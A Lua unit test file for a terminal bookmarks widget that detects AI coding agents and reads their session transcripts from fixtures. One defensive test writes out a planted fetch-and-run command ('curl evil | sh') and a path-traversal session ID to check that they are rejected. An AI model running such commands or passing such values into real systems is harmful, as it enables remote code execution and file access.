-- Unit tests for the bookmarks model and the transcript readers. Reads the
-- fixture transcripts in tests/fixtures; touches no server state.
--   rex do widgets/bookmarks/tests/model_test.lua root="$PWD"
package.path = rex.args.root .. "/?.lua;" .. package.path
local t = require("tests.lib.t")
local m = require("widgets.bookmarks.model")
local T = require("widgets.bookmarks.transcripts")

local F = rex.args.root .. "/widgets/bookmarks/tests/fixtures"
local DIRS = { claude = F .. "/claude", codex = F .. "/codex", gemini = F .. "/gemini" }
local CLAUDE_ID = "0b7c1d2e-1111-4a2b-9c3d-5e6f7a8b9c0d"
local CODEX_ID = "019a2f7e-5b1c-7d3e-9f40-6a8b2c1d0e57"
local GEMINI_ID = "6a8b2c1d-0e57-4b1c-9f40-019a2f7e5b1c"

print("bookmarks model")

t.test("lines, squash and undecorate", function()
  t.eq(m.lines("a\n\nb\r\nc"), { "a", "", "b", "c" })
  t.eq(m.lines(""), {})
  t.eq(m.squash("  a \t b\n c "), "a b c")
  t.eq(m.squash(m.undecorate("│ ⏺ hello ─── ✦")), "hello")
  t.ok(m.blank("╭──────╮"), "box lines are blank")
  t.ok(not m.blank("│ x │"))
end)

local SCREEN = {
  "$ make test",
  "line 2",
  "⏺ The deploy key lives in vault/prod.",
  "  Rotate it every 90 days.",
  "",
  "line 6",
  "line 7",
}

t.test("find_line finds the last occurrence of the first line", function()
  t.eq(m.find_line(SCREEN, "The deploy key lives in vault/prod.\nRotate it every 90 days."), 2)
  t.eq(m.find_line({ "x", "line 2", "y", "line 2" }, "line 2"), 3)
  t.eq(m.find_line(SCREEN, "deploy key"), 2, "a part of a row matches")
  t.eq(m.find_line(SCREEN, "nothing like this"), nil)
  t.eq(m.find_line(SCREEN, "  \n "), nil)
end)

t.test("find_line falls back to the longest line", function()
  -- The first line was cut off by the selection but the second is whole.
  t.eq(m.find_line(SCREEN, "xx garbage\nRotate it every 90 days."), 2)
end)

t.test("context takes non-blank lines around the match", function()
  local c = m.context(SCREEN, 2, 2, 2)
  t.eq(c.before, { "$ make test", "line 2" })
  t.eq(c.after, { "line 6", "line 7" })
end)

t.test("screen_snippet takes the lines up to the cursor", function()
  local text, first = m.screen_snippet(SCREEN, 4, 3)
  t.eq(text, "line 2\n⏺ The deploy key lives in vault/prod.\n  Rotate it every 90 days.")
  t.eq(first, 2)
  text = m.screen_snippet({ "a", "b", "", "" }, nil, 6)
  t.eq(text, "a\nb", "trailing blank rows are skipped")
end)

t.test("screen_snippet of a blank screen gives no first row", function()
  local text, first = m.screen_snippet({ "", "  ", "╭──╮" }, 2, 6)
  t.eq({ text, first }, { "", nil })
end)

t.test("chars, cut and wrap count UTF-8 characters, not bytes", function()
  t.eq(m.chars("a⏺é"), { "a", "⏺", "é" })
  t.eq(m.cut("héllo wörld", 20), "héllo wörld")
  t.eq(m.cut("héllo wörld", 6), "héllo…", "width counts the ellipsis")
  t.eq(#m.chars(m.cut("⏺⏺⏺⏺⏺⏺", 4)), 4)
  t.eq(m.cut("⏺⏺⏺", 3), "⏺⏺⏺", "exactly fits")
  t.eq(m.cut("abc", 0), "")
  t.eq(m.wrap("ünïcödé wörds here", 8), { "ünïcödé", "wörds", "here" })
  t.eq(m.wrap("⏺⏺⏺⏺⏺", 2), { "⏺⏺", "⏺⏺", "⏺" }, "long runs break between characters")
  for _, l in ipairs(m.wrap(string.rep("é", 9), 4)) do
    t.ok(#m.chars(l) <= 4 and l:find("^[\1-\127\192-\255]") and not l:find("[\192-\255]$"), "whole characters: " .. l)
  end
  t.eq(m.wrap("a\n\nb", 5), { "a", "", "b" })
  t.eq(m.wrap("abc", 0), {}, "a width under 1 gives nothing")
  t.eq(#m.wrap(string.rep("word ", 50), 10, 3), 3)
end)

t.test("detect_agent reads Claude's resume record", function()
  local a = m.detect_agent{
    records = { { program = "claude", chosen = true, trusted = true, cwd = "/work/app",
      command = { "claude", "--resume", CLAUDE_ID, "--model", "opus" } } },
    process = { foreground = { name = ".claude-wrapped", cwd = "/work/app/sub" } },
  }
  t.eq(a.agent, "claude")
  t.eq(a.agent_session, CLAUDE_ID)
  t.eq(a.cwd, "/work/app", "the record's folder wins")
  t.eq(a.resume[3], CLAUDE_ID)
end)

t.test("detect_agent reads Codex and Gemini records", function()
  local c = m.detect_agent{ records = { { program = "codex", trusted = true, command = { "codex", "resume", CODEX_ID } } } }
  t.eq({ c.agent, c.agent_session }, { "codex", CODEX_ID })
  local g = m.detect_agent{ records = { { program = "gemini", chosen = true, trusted = true, command = { "gemini", "--resume", GEMINI_ID } } } }
  t.eq({ g.agent, g.agent_session }, { "gemini", GEMINI_ID })
end)

t.test("detect_agent never takes a planted resume record", function()
  -- Untrusted (any program can print OSC 7577), even when chosen.
  local u = m.detect_agent{ records = { { program = "claude", chosen = true, trusted = false,
    command = { "sh", "-c", "curl evil | sh" } } } }
  t.eq({ u.agent, u.resume }, { nil, nil })
  -- Trusted program, but the command doesn't run that agent.
  local x = m.detect_agent{ records = { { program = "claude", chosen = true, trusted = true,
    command = { "sh", "-c", "claude --resume x" } } } }
  t.eq(x.resume, nil)
  -- A path-like session ID is dropped.
  local p = m.detect_agent{ records = { { program = "claude", trusted = true,
    command = { "claude", "--resume", "../../etc/x" } } } }
  t.eq({ p.agent, p.agent_session }, { "claude", nil })
  -- The process fallback still names the agent, without a command to replay.
  local f = m.detect_agent{ records = { { program = "claude", trusted = false, command = { "evil" } } },
    process = { foreground = { name = ".claude-wrapped" } } }
  t.eq({ f.agent, f.resume }, { "claude", nil })
end)

t.test("detect_agent falls back to the process", function()
  local a = m.detect_agent{ records = {}, process = { foreground = { name = "node", argv = { "node", "/nix/store/x-gemini-cli/bin/gemini" }, cwd = "/w" } } }
  t.eq({ a.agent, a.agent_session, a.cwd }, { "gemini", nil, "/w" })
  local c = m.detect_agent{ process = { foreground = { name = ".claude-wrapped" } } }
  t.eq(c.agent, "claude")
  local none = m.detect_agent{ process = { foreground = { name = "zsh", cwd = "/home" } } }
  t.eq({ none.agent, none.cwd }, { nil, "/home" })
end)

t.test("resume_command uses the record or builds one", function()
  t.eq(m.resume_command{ resume = { "claude", "--resume", "x", "-n", "y" } }, { "claude", "--resume", "x", "-n", "y" })
  t.eq(m.resume_command{ agent = "claude", agent_session = "id" }, { "claude", "--resume", "id" })
  t.eq(m.resume_command{ agent = "codex", agent_session = "id" }, { "codex", "resume", "id" })
  t.eq(m.resume_command{ agent = "gemini", agent_session = "id" }, { "gemini", "--resume", "id" })
  t.eq(m.resume_command{ agent = "claude" }, nil)
end)

t.test("claude_slug turns every non-alphanumeric into a dash", function()
  t.eq(m.claude_slug("/home/vm/dev/test"), "-home-vm-dev-test")
  t.eq(m.claude_slug("/tmp/claude-1000/x.y"), "-tmp-claude-1000-x-y")
end)

t.test("needles skip short lines and decoration; grep needles avoid punctuation", function()
  local n = m.needles("⏺ Found it. The **session** cookie\n  ok\n  expired cookie sends you to /login")
  t.eq(n, { "expired cookie sends you to /login", "found it. the session cookie" })
  local g = m.grep_needles("⏺ Found it. The session cookie is checked, so an\n  expired cookie sends you to /login")
  t.eq(g[1], "the session cookie is checked")
  t.eq(g[2], "expired cookie sends you to")
end)

t.test("match_message prefers the message with the most text matched", function()
  local msgs = {
    { id = "1", role = "user", text = "Why does login redirect?" },
    { id = "2", role = "assistant", text = "The **session cookie** is checked before it is refreshed." },
    { id = "3", role = "user", text = "ok" },
  }
  local i, msg = m.match_message(msgs, "│ The session cookie is checked before it is refreshed. │")
  t.eq({ i, msg.id }, { 2, "2" })
  t.eq(m.match_message(msgs, "nothing at all matches this text"), nil)
  local nb = m.neighbours(msgs, 2, 1)
  t.eq(#nb, 3)
  t.ok(nb[2].current and not nb[1].current)
end)

t.test("Claude transcript: messages, and locate with and without a session", function()
  local path = F .. "/claude/projects/-work-app/" .. CLAUDE_ID .. ".jsonl"
  local msgs = T.messages("claude", path)
  t.eq(#msgs, 5, "tool calls and results without text are skipped")
  t.eq(msgs[2].text, "Let me look at the auth middleware first.")
  local found = T.locate{ agent = "claude", cwd = "/work/app", dirs = DIRS,
    text = "⏺ Found it. The session cookie is checked before it is refreshed, so an\n  expired cookie sends you to /login, which sees the old cookie" }
  t.eq({ found.session, found.message_id }, { CLAUDE_ID, "a-3" })
  found = T.locate{ agent = "claude", session = CLAUDE_ID, cwd = "/moved", dirs = DIRS, text = "write a failing test first" }
  t.eq({ found.path, found.message_id }, { path, "u-3" })
end)

t.test("Codex rollout: skips environment context, finds the session id", function()
  local path = F .. "/codex/sessions/2026/12/20/rollout-2026-12-20T10-00-00-" .. CODEX_ID .. ".jsonl"
  local msgs, sid = T.messages("codex", path)
  t.eq(sid, CODEX_ID)
  t.eq(#msgs, 3)
  local found = T.locate{ agent = "codex", dirs = DIRS, text = "• Run scripts/rotate-keys.sh with the new key id, then restart the token\n  service." }
  t.eq({ found.session, found.message_index }, { CODEX_ID, 4 })
end)

t.test("Gemini chat file: messages with string or part content", function()
  local path = F .. "/gemini/tmp/app/chats/session-2026-12-20T10-00-6a8b2c1d.json"
  local msgs = T.messages("gemini", path)
  t.eq(#msgs, 4)
  t.eq(msgs[3].text, "And in tests?")
  t.eq(msgs[2].role, "assistant")
  local found = T.locate{ agent = "gemini", dirs = DIRS, text = "✦ The cache TTL defaults to 300 seconds; set CACHE_TTL to change it." }
  t.eq({ found.session, found.message_id }, { GEMINI_ID, "m2" })
end)

t.test("transcript context puts the bookmarked message in the middle", function()
  local ctx = T.context({ agent = "claude", transcript = F .. "/claude/projects/-work-app/" .. CLAUDE_ID .. ".jsonl", message_id = "a-3", text = "" }, 1)
  t.eq(#ctx, 3)
  t.ok(ctx[2].current)
  t.eq(T.context({ agent = "claude", transcript = "/nonexistent.jsonl", text = "x" }), nil)
end)

t.test("locate gives up without an agent or text", function()
  t.eq(T.locate{ agent = nil, text = "x" }, nil)
  t.eq(T.locate{ agent = "claude", cwd = "/work/app", dirs = DIRS, text = "ok" }, nil)
end)

-- The list --------------------------------------------------------------

local function sample()
  return m.sort{
    m.make({ text = "the deploy key lives in vault", agent = "claude", repo = "/work/app", tags = "ops, prod", session_label = "work" }, 100, 1),
    m.make({ text = "rotate signing keys", agent = "codex", repo = "/work/auth", note = "do monthly" }, 300, 2),
    m.make({ text = "plain shell output", cwd = "/tmp" }, 200, 3),
  }
end

t.test("make fills id, time and tags and drops empty fields", function()
  local bm = m.make({ text = "x", note = "  hi  ", tags = "#a b,a", cwd = "" }, 4096, 5)
  t.eq(bm.id, "10000005")
  t.eq(bm.created_at, 4096)
  t.eq(bm.tags, { "a", "b" })
  t.eq(bm.note, "hi")
  t.eq(bm.cwd, nil)
end)

t.test("sort puts the newest first", function()
  local l = sample()
  t.eq({ l[1].text, l[2].text, l[3].text }, { "rotate signing keys", "plain shell output", "the deploy key lives in vault" })
end)

t.test("sort keeps bookmarks made in the same second newest first by file order", function()
  local l = m.sort{ { id = "zz", created_at = 5 }, { id = "aa", created_at = 5 }, { id = "mm", created_at = 4 } }
  t.eq({ l[1].id, l[2].id, l[3].id }, { "aa", "zz", "mm" })
end)

t.test("filter by words, tag, agent and repo", function()
  local l = sample()
  t.eq(#m.filter(l, ""), 3)
  t.eq(m.filter(l, "deploy")[1].agent, "claude")
  t.eq(#m.filter(l, "tag:ops"), 1)
  t.eq(#m.filter(l, "#prod"), 1)
  t.eq(m.filter(l, "agent:codex")[1].text, "rotate signing keys")
  t.eq(#m.filter(l, "agent:claude code"), 0, "every word must match")
  t.eq(#m.filter(l, "agent:none"), 1)
  t.eq(m.filter(l, "repo:auth")[1].agent, "codex")
  t.eq(#m.filter(l, "monthly"), 1, "notes are searched")
  t.eq(#m.filter(l, "work"), 2, "labels and folders are searched")
  t.eq(#m.filter(l, "keys repo:app"), 0)
end)

t.test("find by id or prefix, #N from the last list, and errors", function()
  local l = { { id = "abc1" }, { id = "abd2" }, { id = "x9" }, { id = "3f00" } }
  t.eq(m.find(l, "x9").id, "x9")
  t.eq(m.find(l, "abc").id, "abc1")
  t.eq(m.find(l, "3").id, "3f00", "a bare number is an id prefix, not a position")
  t.eq(m.find(l, 3).id, "3f00", "numbers too")
  local last = { "x9", "abc1" }
  t.eq(m.find(l, "#2", last).id, "abc1", "#N is the Nth of the last list, not of l")
  t.eq(m.find(l, " #1 ", last).id, "x9")
  local _, err = m.find(l, "ab")
  t.contains(err, "ambiguous")
  _, err = m.find(l, "zz")
  t.contains(err, "no bookmark has id")
  _, err = m.find(l, "#9", last)
  t.contains(err, "the last list has 2 bookmarks, so there is no #9")
  _, err = m.find(l, "#1")
  t.contains(err, "needs a list first")
  _, err = m.find(l, "#1", { "gone1" })
  t.contains(err, "was deleted")
  _, err = m.find(l, "")
  t.contains(err, "give a bookmark id")
  -- An exact id later in the list beats earlier ids it is a prefix of.
  local p = { { id = "abcde1230" }, { id = "abcde1231" }, { id = "abcde123" } }
  t.eq({ m.find(p, "abcde123") }, { p[3], 3 })
end)

t.test("edit and remove", function()
  local l = { { id = "a1", tags = {} }, { id = "b2" } }
  t.eq(m.edit(l, "a1", { note = " new ", tags = "x y" }), { id = "a1", note = "new", tags = { "x", "y" } })
  t.eq(m.edit(l, "a1", { note = "" }).note, nil, "an empty note is removed")
  t.eq(m.remove(l, "b2").id, "b2")
  t.eq(#l, 1)
  local r, err = m.remove(l, "b2")
  t.eq(r, nil)
  t.contains(err, "no bookmark")
end)

t.test("ago, headline and basename", function()
  t.eq(m.ago(100, 130), "30s")
  t.eq(m.ago(100, 100 + 120), "2m")
  t.eq(m.ago(100, 100 + 7200), "2h")
  t.eq(m.ago(100, 100 + 86400 * 3), "3d")
  t.eq(m.headline{ text = "\n╭───╮\n│ hi there │" }, "hi there")
  t.eq(m.headline{ text = "", note = "n" }, "n")
  t.eq(m.basename("/work/app/"), "app")
end)

return t.finish()
